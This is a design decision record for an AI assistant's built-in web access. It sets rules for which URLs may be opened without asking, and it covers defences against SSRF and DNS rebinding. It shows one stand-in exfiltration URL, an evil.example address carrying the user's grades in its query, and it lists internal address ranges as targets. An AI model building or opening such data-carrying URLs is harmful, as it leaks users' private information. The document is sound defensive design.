# 0022. Web access is built in, and opens strangers' addresses only after asking

- **Status**: Accepted (Phase 4)
- **Date**: 2026-12-30
- **Requirements**: FR-27, FR-10, NFR-4, NFR-5

## Context

[ADR 0009](0009-integrations-as-mcp-servers.md) makes integrations MCP servers. Web access
needs things a separate server can't know: what the user wrote in this conversation, what a
search found in it, and whether it holds private content.

Reading pages has two risks. The address of a page is itself a message to its owner:
`https://evil.example/?q=<your grades>` hands them over just by being opened. And a program
that opens any address can be sent to this computer or the home network, where routers and
other services trust whoever can reach them.

## Decision

`web_search` and `read_page` are **part of Friday**, not an MCP server. Tavily is the search
service, behind the `WebSearch` port ([ADR 0020](0020-separate-search-service.md)).

- **Addresses.** `read_page` opens without asking only the exact addresses that a search found
  in this conversation, or that the user wrote in it. It asks before any other, showing the
  whole address. That includes links inside a page, an excerpt or an email. What was found is
  kept in memory: after a restart Friday asks again.
- **Never inside.** Only http and https. A name is resolved once, all its addresses must be
  public, and the connection goes to those same addresses, so a name can't change its answer in
  between (DNS rebinding). Every redirect is checked again. Loopback, private, link-local,
  carrier-grade NAT (Tailscale), unique-local and IPv4-mapped addresses are refused, and so are
  public ones that are this computer's own or on its IPv6 network. Approving doesn't change that.
- **Limits.** 20 seconds, 3 MB, 5 redirects, text only. No cookies, no sign-in, no proxy.

## Consequences

- The rules sit in the domain and the use case, and tests cover them without a network.
- Pages that need a browser to show their text, PDFs, and sites that refuse programs can't be
  read.
- A redirect may lead anywhere public without asking. The site chooses it, and learns nothing
  it didn't have.
- Someone who controls several search results could learn which one was opened. That's accepted:
  asking for every result would make the question meaningless.

## Alternatives considered

- **An MCP server for the web**: it would need the conversation's contents to decide, which is
  more than a server should get.
- **Allowing whole sites** once one of their pages is known: the rest of the address can still
  carry data to them.
- **Checking the name, then letting the HTTP library connect**: it resolves the name again, and
  the answer may be another one.
